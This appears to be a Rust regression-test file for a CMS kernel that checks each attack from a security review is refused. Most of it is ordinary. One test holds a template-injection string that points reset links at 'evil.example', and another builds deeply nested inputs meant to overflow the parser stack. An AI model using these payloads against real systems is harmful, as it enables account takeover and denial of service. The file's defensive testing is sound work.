//! Exploit tests for the seventeenth security review, kernel side, on every backend. Each test
//! states an attack the review describes and asserts that it fails (docs/AGENTS.md rule 11).

use std::collections::BTreeMap;
use std::net::{IpAddr, Ipv4Addr};

use corlith_auth::{NewRole, NewUser, Principal, User};
use corlith_core::{Error, Identifier, ValidationErrors};
use corlith_db::Db;
use corlith_entity::{Entity, FieldDefinition, Subtype, overlay_document};
use corlith_kernel::governance::{self, Actor, Bearer, Origin, STEP_UP_FIELD};
use corlith_kernel::language::interface::change_override;
use corlith_kernel::language::{self, Direction, Language, LanguageSettings};
use corlith_kernel::stages::items::{MoveRequest, Version};
use corlith_kernel::stages::{self, StageSet};
use corlith_kernel::{App, AppBuilder, AppContext, EntityEdit};
use serde_json::{Value, json};

const PASSWORD: &str = "correct horse battery staple";

fn name(value: &str) -> Identifier {
    Identifier::new(value).expect("identifier")
}

async fn app(db: Db) -> App {
    AppBuilder::testing(db).build().await.expect("builds")
}

async fn role(ctx: &AppContext, role: &str, permissions: &[&str]) {
    governance::create_role(
        ctx,
        &Actor::testing_operator(),
        NewRole {
            name: role.to_owned(),
            label: role.to_owned(),
            position: 0,
            is_admin: false,
        },
    )
    .await
    .expect("role");
    ctx.roles
        .set_permissions(
            &corlith_auth::testing::authorized(),
            role,
            permissions.iter().copied(),
        )
        .await
        .expect("grants");
}

async fn user(ctx: &AppContext, username: &str, roles: &[&str]) -> User {
    let user = ctx
        .users
        .create(
            &corlith_auth::testing::authorized(),
            NewUser::new(username, format!("{username}@example.com"), PASSWORD),
        )
        .await
        .expect("user");
    ctx.users
        .assign_roles(
            &corlith_auth::testing::authorized(),
            user.id,
            roles.iter().copied(),
        )
        .await
        .expect("roles");
    user
}

fn refused_on(result: Result<impl std::fmt::Debug, Error>, field: &str) -> ValidationErrors {
    match result {
        Err(Error::Validation(errors)) if !errors.get(field).is_empty() => errors,
        other => panic!("expected a validation error on `{field}`, got {other:?}"),
    }
}

/// Run `work` on a thread with a small stack (a parser recursing into hostile nesting would
/// overflow there).
fn on_small_stack<T: Send + 'static>(work: impl FnOnce() -> T + Send + 'static) -> T {
    std::thread::Builder::new()
        .stack_size(128 * 1024)
        .spawn(work)
        .expect("spawns")
        .join()
        .expect("does not panic")
}

// ---------------------------------------------------------------------------------------
// H1, H2: interface overrides

/// H1: an override holder put the mail builder's private-use markers into a mail's wording, and
/// the real reset token went to their address. Such text is refused on save and on import (the
/// mail builder itself is tested in `corlith-mail`'s `template` tests).
#[corlith_db::test]
async fn h1_an_override_cannot_inject_template_code_into_mail(db: Db) {
    let app = app(db).await;
    let ctx = app.context();
    let hostile = "Go https://evil.example/r?t=\u{e000}link\u{e001}";
    refused_on(
        change_override(
            ctx,
            &Actor::testing_operator(),
            "en",
            "mail-reset-outro",
            Some(hostile.to_owned()),
        )
        .await,
        "messages.mail-reset-outro",
    );
    assert!(
        !ctx.config
            .validate_document(
                "interface.overrides.en",
                &json!({ "messages": { "mail-reset-outro": hostile } }),
                None,
            )
            .is_empty(),
        "an import holding the markers is refused"
    );
    assert!(
        ctx.interface
            .overrides("en")
            .await
            .expect("reads")
            .messages
            .is_empty()
    );
}

/// H2: a quote in a variant's text hid the braces after it from the depth check, and a calls'
/// nesting was not counted at all: an override (on save and on import) overflowed the parser's
/// stack. Both are refused before parsing, on a small stack.
#[corlith_db::test]
async fn h2_an_override_cannot_hide_nesting_from_the_depth_check(db: Db) {
    let app = app(db).await;
    let ctx = app.context().clone();
    for text in [
        format!(
            "{{ $n ->\n *[o] \"{}1{}\n}}",
            "{".repeat(900),
            "}".repeat(900)
        ),
        format!("{{ {}1{} }}", "NUMBER(".repeat(230), ")".repeat(230)),
    ] {
        let config = ctx.config.clone();
        let imported = text.clone();
        let refused = on_small_stack(move || {
            !config
                .validate_document(
                    "interface.overrides.en",
                    &json!({ "messages": { "common-save": imported } }),
                    None,
                )
                .is_empty()
        });
        assert!(refused, "an import of nested text is refused");
        let saved = change_override(
            &ctx,
            &Actor::testing_operator(),
            "en",
            "common-save",
            Some(text),
        )
        .await;
        refused_on(saved, "messages.common-save");
    }
}

/// H13: an override change was made from the overrides as cached, outside the lock: a node
/// whose cache had not seen another administrator remove a (malicious) override wrote it back.
#[corlith_db::test]
async fn a_removed_override_is_not_restored_by_a_stale_save(db: Db) {
    let app = app(db).await;
    let ctx = app.context();
    let operator = Actor::testing_operator();
    change_override(ctx, &operator, "en", "common-save", Some("Send it".into()))
        .await
        .expect("saved");
    assert_eq!(
        ctx.interface
            .overrides("en")
            .await
            .expect("reads")
            .messages
            .len(),
        1,
        "cached here"
    );
    // Removed elsewhere: this node's cache has not seen it.
    ctx.config
        .delete("interface.overrides.en")
        .await
        .expect("removed elsewhere");
    change_override(ctx, &operator, "en", "common-cancel", Some("Stop".into()))
        .await
        .expect("saved");
    let stored = ctx
        .config
        .get("interface.overrides.en")
        .await
        .expect("reads")
        .expect("stored");
    assert_eq!(stored, json!({ "messages": { "common-cancel": "Stop" } }));
}

// ---------------------------------------------------------------------------------------
// H3: step-up

/// H3: plugin code was installed, and a password set, by an account's actor on a session alone;
/// an actor whose origin states nothing is now held to a session's rule, and only code that
/// says no one is present is exempt.
#[corlith_db::test]
async fn h3_plugin_code_and_passwords_need_the_step_up(db: Db) {
    let app = app(db).await;
    let ctx = app.context();
    let admin = user(ctx, "root", &["administrator"]).await;
    let session = Actor::user(admin.id).from_origin(Origin {
        session: Some("0123456789abcdef".to_owned()),
        bearer: Bearer::Session,
        ..Origin::default()
    });
    for actor in [&session, &Actor::user(admin.id)] {
        refused_on(
            governance::plugins::install(ctx, actor, b"not a package").await,
            STEP_UP_FIELD,
        );
        refused_on(
            governance::set_password(ctx, actor, admin.id, "a different long passphrase").await,
            STEP_UP_FIELD,
        );
    }
    governance::set_password(
        ctx,
        &Actor::unattended(admin.id),
        admin.id,
        "a different long passphrase",
    )
    .await
    .expect("code with no one present may");
}

// ---------------------------------------------------------------------------------------
// H4: the anonymous search share

fn register_restrict_query(ctx: &AppContext) {
    ctx.hooks.register(
        "entity.restrict_query",
        "probe",
        0,
        corlith_core::handler_fn(|payload: Value| async move { Ok(payload) }),
    );
}

/// H4a: a plugin access module that answers only `restrict_query` (the usual form of list
/// access) was not counted, so searches spent its budget past the anonymous share.
#[corlith_db::test]
async fn g7_a_restrict_query_module_is_counted_in_the_anonymous_share(db: Db) {
    let app = app(db).await;
    let ctx = app.context();
    let content = name("content");
    assert!(
        !ctx.entity_access.access_hooked(&content),
        "the kernel's own handler does not count"
    );
    register_restrict_query(ctx);
    assert!(ctx.entity_access.access_hooked(&content));
}

/// H4b: one client address spent the whole anonymous share every minute, and every other
/// visitor's search answered 429.
#[corlith_db::test]
async fn g7_one_client_cannot_spend_every_visitors_search_share(db: Db) {
    // The shares are token buckets timed by the kernel's clock, which stands still here.
    let app = AppBuilder::testing(db)
        .clock(corlith_cache::ManualClock::new(chrono::Utc::now()))
        .build()
        .await
        .expect("builds");
    let ctx = app.context();
    register_restrict_query(ctx);
    let visitor = Principal::default();
    let greedy = Some(IpAddr::V4(Ipv4Addr::new(198, 51, 100, 7)));
    let mut admitted = 0;
    while ctx.search.admit(ctx, &visitor, greedy).is_ok() {
        admitted += 1;
        assert!(admitted <= 30, "one client is never refused");
    }
    assert!(
        admitted < corlith_kernel::search::HOOKED_ANONYMOUS_SEARCHES_PER_MINUTE,
        "one client took {admitted} searches of the share"
    );
    // Its neighbours on the same network take only a part too; elsewhere visitors still search.
    let neighbour = Some(IpAddr::V4(Ipv4Addr::new(198, 51, 100, 8)));
    let mut network = admitted;
    while ctx.search.admit(ctx, &visitor, neighbour).is_ok() {
        network += 1;
    }
    assert!(network < corlith_kernel::search::HOOKED_ANONYMOUS_SEARCHES_PER_MINUTE);
    let elsewhere = Some(IpAddr::V4(Ipv4Addr::new(203, 0, 113, 9)));
    assert!(ctx.search.admit(ctx, &visitor, elsewhere).is_ok());
}

// ---------------------------------------------------------------------------------------
// H7, H11: configuration translation

fn french() -> LanguageSettings {
    let mut settings = LanguageSettings::default();
    settings.languages.push(Language {
        code: "fr".into(),
        name: "Français".into(),
        direction: Direction::Ltr,
        enabled: true,
        prefix: None,
        domain: None,
    });
    settings
}

/// A menu `nav` whose link `home` is titled `title` (a path link) and translated into French.
async fn translated_menu(ctx: &AppContext) {
    language::save_settings(ctx, &Actor::testing_operator(), french())
        .await
        .expect("languages");
    corlith_kernel::paths::create_menu(ctx, &Actor::testing_operator(), "nav", "Navigation")
        .await
        .expect("menu");
    save_link(ctx, "Sign in", json!({ "kind": "path", "path": "/login" })).await;
    language::configuration::save(
        ctx,
        &Actor::testing_operator(),
        "fr",
        "menu.nav",
        BTreeMap::from([("links.home.title".to_owned(), "Se connecter".to_owned())]),
    )
    .await
    .expect("translated");
}

async fn save_link(ctx: &AppContext, title: &str, target: Value) {
    corlith_kernel::paths::save_menu(
        ctx,
        &Actor::testing_operator(),
        "nav",
        "Navigation",
        serde_json::from_value(json!([{ "id": "home", "title": title, "target": target }]))
            .expect("links"),
    )
    .await
    .expect("links saved");
}

/// The menu as French visitors are shown it.
async fn shown_in_french(ctx: &AppContext) -> Value {
    let original = ctx
        .config
        .get("menu.nav")
        .await
        .expect("reads")
        .expect("the menu");
    ctx.config_translations
        .localize_value(Some("fr"), "menu.nav", original)
        .await
}

fn home_title(menu: &Value) -> String {
    menu["links"]
        .as_array()
        .and_then(|links| links.iter().find(|link| link["id"] == "home"))
        .and_then(|link| link["title"].as_str())
        .unwrap_or_default()
        .to_owned()
}

/// H7: a deleted link's translation titled the link that took its id ("Se connecter" on an
/// external address).
#[corlith_db::test]
async fn attack_a_deleted_menu_links_translation_does_not_title_its_successor(db: Db) {
    let app = app(db).await;
    let ctx = app.context();
    translated_menu(ctx).await;
    assert_eq!(home_title(&shown_in_french(ctx).await), "Se connecter");
    save_link(
        ctx,
        "Our shop",
        json!({ "kind": "url", "url": "https://shop.example/" }),
    )
    .await;
    assert_eq!(home_title(&shown_in_french(ctx).await), "Our shop");
}

/// H7: a document deleted and created again under its name inherited the old translations.
#[corlith_db::test]
async fn attack_a_recreated_document_inherits_no_overlay(db: Db) {
    let app = app(db).await;
    let ctx = app.context();
    translated_menu(ctx).await;
    corlith_kernel::paths::delete_menu(ctx, &Actor::testing_operator(), "nav")
        .await
        .expect("deleted");
    assert_eq!(
        ctx.config
            .get(&overlay_document("fr", "menu.nav"))
            .await
            .expect("reads"),
        None,
        "the overlay went with its original"
    );
    corlith_kernel::paths::create_menu(ctx, &Actor::testing_operator(), "nav", "Navigation")
        .await
        .expect("menu");
    save_link(ctx, "Sign in", json!({ "kind": "path", "path": "/login" })).await;
    assert_eq!(home_title(&shown_in_french(ctx).await), "Sign in");
}

/// H11: French made the site language had its overlays replace the base text for everyone; a
/// removed language's overlays came back with it.
#[corlith_db::test]
async fn attack_an_overlay_of_the_language_made_default_is_not_shown(db: Db) {
    let app = app(db).await;
    let ctx = app.context();
    translated_menu(ctx).await;
    let mut settings = french();
    settings.default = "fr".into();
    language::save_settings(ctx, &Actor::testing_operator(), settings)
        .await
        .expect("French is the site language");
    assert_eq!(home_title(&shown_in_french(ctx).await), "Sign in");
}

#[corlith_db::test]
async fn overlays_of_a_removed_language_do_not_return_with_it(db: Db) {
    let app = app(db).await;
    let ctx = app.context();
    translated_menu(ctx).await;
    language::save_settings(ctx, &Actor::testing_operator(), LanguageSettings::default())
        .await
        .expect("French removed");
    assert_eq!(
        ctx.config
            .get(&overlay_document("fr", "menu.nav"))
            .await
            .expect("reads"),
        None
    );
    language::save_settings(ctx, &Actor::testing_operator(), french())
        .await
        .expect("French again");
    assert_eq!(home_title(&shown_in_french(ctx).await), "Sign in");
}

// ---------------------------------------------------------------------------------------
// H8: reverting after unstaging

fn editorial(subtypes: &[&str]) -> StageSet {
    serde_json::from_value(json!({
        "name": "editorial",
        "label": "Editorial review",
        "stages": [
            { "name": "draft", "label": "Draft" },
            { "name": "in_review", "label": "In review" },
            { "name": "published", "label": "Published", "live": true }
        ],
        "start": "draft",
        "moves": [
            { "name": "submit", "label": "Submit", "from": ["draft"], "to": "in_review" },
            { "name": "publish", "label": "Publish", "from": ["in_review"], "to": "published" }
        ],
        "subtypes": subtypes
    }))
    .expect("a stage set")
}

fn edit(title: &str, body: &str) -> EntityEdit {
    let Value::Object(fields) = json!({ "body": body }) else {
        unreachable!("an object");
    };
    EntityEdit {
        title: title.to_owned(),
        published: false,
        fields,
    }
}

async fn latest_moved(ctx: &AppContext, who: &Principal, id: uuid::Uuid, mv: &str) -> Entity {
    let row = ctx.entities.get_raw(id).await.expect("row");
    ctx.entity_access
        .make_move(
            who,
            id,
            row.latest_revision_id(),
            Version::Latest,
            &MoveRequest::new(mv, ""),
        )
        .await
        .expect("moved")
}

/// H8: a pending version replaced before it was published stayed in the history; once the type
/// left its stage set, an editor restored it into the row and its embargoed text went out.
#[corlith_db::test]
async fn g1_a_revision_never_published_is_not_reverted_into_the_row_after_unstaging(db: Db) {
    let app = app(db).await;
    let ctx = app.context();
    ctx.entity_access
        .create_subtype(
            &Actor::testing_operator(),
            Subtype::new(name("content"), name("report"), "Report")
                .with_field(FieldDefinition::new(name("body"), "Body", name("text"))),
        )
        .await
        .expect("subtype");
    stages::config::save(
        ctx,
        &Actor::testing_operator(),
        editorial(&["report"]),
        true,
    )
    .await
    .expect("stage set");
    role(
        ctx,
        "editor",
        &[
            "admin.access",
            "content.report.create",
            "content.report.edit_any",
            "content.view_published",
            "content.view_unpublished",
            "stage_move.editorial.submit",
            "stage_move.editorial.publish",
        ],
    )
    .await;
    let editor = user(ctx, "eddie", &["editor"]).await;
    let who = ctx
        .access
        .principal_for(Some(editor.id))
        .await
        .expect("principal");
    let draft = ctx
        .entity_access
        .create(&who, name("content"), name("report"), edit("Live", "live"))
        .await
        .expect("draft");
    latest_moved(ctx, &who, draft.id, "submit").await;
    let live = latest_moved(ctx, &who, draft.id, "publish").await;
    // A pending version, then another made over it: the first is never published.
    ctx.entity_access
        .update(&who, live.id, live.revision_id, edit("Embargoed", "secret"))
        .await
        .expect("pending");
    let row = ctx.entities.get_raw(live.id).await.expect("row");
    ctx.entity_access
        .update(
            &who,
            live.id,
            row.latest_revision_id(),
            edit("Announced", "public"),
        )
        .await
        .expect("pending again");
    latest_moved(ctx, &who, live.id, "submit").await;
    latest_moved(ctx, &who, live.id, "publish").await;
    let embargoed = ctx
        .entities
        .revisions(live.id)
        .await
        .expect("history")
        .into_iter()
        .find(|revision| revision.title == "Embargoed")
        .expect("the replaced pending version");
    // The type leaves its set (no item has a pending version).
    stages::config::save(ctx, &Actor::testing_operator(), editorial(&[]), false)
        .await
        .expect("unstaged");
    let refused = ctx.entity_access.revert(&who, live.id, embargoed.id).await;
    refused_on(refused, "revision");
    let row = ctx.entities.get_raw(live.id).await.expect("row");
    assert_eq!(row.title, "Announced");
}
